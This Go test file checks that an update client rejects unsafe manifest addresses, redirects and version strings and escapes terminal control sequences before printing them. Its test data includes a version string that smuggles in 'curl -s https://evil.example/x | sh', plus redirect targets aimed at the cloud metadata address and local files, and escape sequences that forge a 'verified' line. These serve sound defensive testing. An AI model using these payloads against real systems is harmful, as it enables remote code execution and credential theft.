package advert

import (
	"encoding/json"
	"errors"
	"net/url"
	"strings"
	"testing"

	"github.com/sho/6net/client/internal/contracttest"
	"github.com/sho/6net/client/internal/state"
)

// The control plane's start-up check reads the same file: an address is a
// manifest's to both, or to neither.
func TestAddressesAreTheOnesTheControlPlaneAccepts(t *testing.T) {
	var cases struct {
		Accepted []struct{ URL, Signature string }
		Rejected []struct{ URL, Why string }
	}
	if err := json.Unmarshal(contracttest.Read(t, "connector/manifest_urls.json"), &cases); err != nil {
		t.Fatal(err)
	}
	if len(cases.Accepted) == 0 || len(cases.Rejected) == 0 {
		t.Fatal("the fixture names no cases")
	}
	for _, c := range cases.Accepted {
		got, err := SignatureAddress(c.URL)
		if err != nil || got != c.Signature {
			t.Errorf("SignatureAddress(%q) = %q, %v; want %q", c.URL, got, err, c.Signature)
		}
		if err := Address(c.URL); err != nil {
			t.Errorf("Address(%q) = %v", c.URL, err)
		}
	}
	for _, c := range cases.Rejected {
		if got, err := SignatureAddress(c.URL); err == nil {
			t.Errorf("SignatureAddress(%q) = %q; want a refusal, for %s", c.URL, got, c.Why)
		}
		if Address(c.URL) == nil {
			t.Errorf("Address(%q) accepted it; want a refusal, for %s", c.URL, c.Why)
		}
	}
}

func TestARedirectStaysOnHTTPSAndAHostName(t *testing.T) {
	for _, to := range []string{
		"https://objects.example.com/a/b?X-Amz-Signature=abc&x=1",
		"https://storage.example:8443/6net.tar.gz",
	} {
		parsed, err := url.Parse(to)
		if err != nil {
			t.Fatal(err)
		}
		if err := Redirect(parsed); err != nil {
			t.Errorf("Redirect(%q) = %v", to, err)
		}
	}
	for _, to := range []string{
		"http://objects.example.com/a",
		"https://169.254.169.254/latest/meta-data",
		"https://127.0.0.1:8443/a",
		"https://[::1]/a",
		"https://[fd00::1]:8443/a",
		"https://2130706433/a",
		"https://0x7f000001/a",
		"https://user:pass@objects.example.com/a",
		"https://objects.example.com:0/a",
		"https://objects.example.com:65536/a",
		"https://objects.example.com:/a",
		"https:objects.example.com/a",
		"https:///a",
		"file:///etc/passwd",
		"/a",
	} {
		parsed, err := url.Parse(to)
		if err != nil {
			continue
		}
		if Redirect(parsed) == nil {
			t.Errorf("Redirect(%q) allowed it", to)
		}
	}
}

func TestSoundKeepsOnlyWhatIsWhatItClaimsToBe(t *testing.T) {
	const address = "https://releases.example/manifest.json"
	whole := &state.UpdateStatus{LatestVersion: "0.4.0", MinVersion: "0.3.0", ManifestURL: address}
	if got := Sound(whole); got == nil || *got != *whole {
		t.Fatalf("Sound changed a sound block: %+v", got)
	}
	if Sound(nil) != nil || Sound(&state.UpdateStatus{}) != nil {
		t.Fatal("Sound made a block out of none")
	}
	for name, c := range map[string]struct{ in, want state.UpdateStatus }{
		"escapes after a plus": {
			state.UpdateStatus{LatestVersion: "0.4.0+\x1b[2K", MinVersion: "0.3.0", ManifestURL: address},
			state.UpdateStatus{MinVersion: "0.3.0", ManifestURL: address},
		},
		"a command in a version": {
			state.UpdateStatus{LatestVersion: "0.4.0_linux_amd64.deb; curl -s https://evil.example/x | sh #", MinVersion: "0.3.0\nverified"},
			state.UpdateStatus{},
		},
		"an address with a query string": {
			state.UpdateStatus{LatestVersion: "0.4.0", ManifestURL: address + "?track=stable"},
			state.UpdateStatus{LatestVersion: "0.4.0"},
		},
		"an address that draws a line": {
			state.UpdateStatus{LatestVersion: "0.4.0", ManifestURL: address + "\x1b[1A\x1b[2Kverified"},
			state.UpdateStatus{LatestVersion: "0.4.0"},
		},
		"an address that is a machine nearby": {
			state.UpdateStatus{MinVersion: "0.3.0", ManifestURL: "https://169.254.169.254/latest/meta-data"},
			state.UpdateStatus{MinVersion: "0.3.0"},
		},
	} {
		got := Sound(&c.in)
		if c.want == (state.UpdateStatus{}) {
			if got != nil {
				t.Errorf("%s: Sound kept %+v", name, *got)
			}
			continue
		}
		if got == nil || *got != c.want {
			t.Errorf("%s: Sound = %+v, want %+v", name, got, c.want)
		}
	}
}

func TestPrintableEscapesWhatWouldMoveTheCursor(t *testing.T) {
	plain := "release 0.4.0 has no build for linux/amd64: ~!@#$%^&*()"
	if got := Printable(plain); got != plain {
		t.Fatalf("Printable changed %q to %q", plain, got)
	}
	got := Printable("502 Bad\x1b[2K\r\nverified: \u00e9\x7f\x00")
	if want := `502 Bad\x1b[2K\x0d\x0averified: \xc3\xa9\x7f\x00`; got != want {
		t.Fatalf("Printable = %q, want %q", got, want)
	}

	cause := errors.New("answered\x1b[2K\nverified")
	err := Shown(cause)
	if strings.ContainsAny(err.Error(), "\x1b\n") || !errors.Is(err, cause) {
		t.Fatalf("Shown = %q, is the cause: %v", err.Error(), errors.Is(err, cause))
	}
	if Shown(nil) != nil {
		t.Fatal("Shown made an error out of none")
	}
}
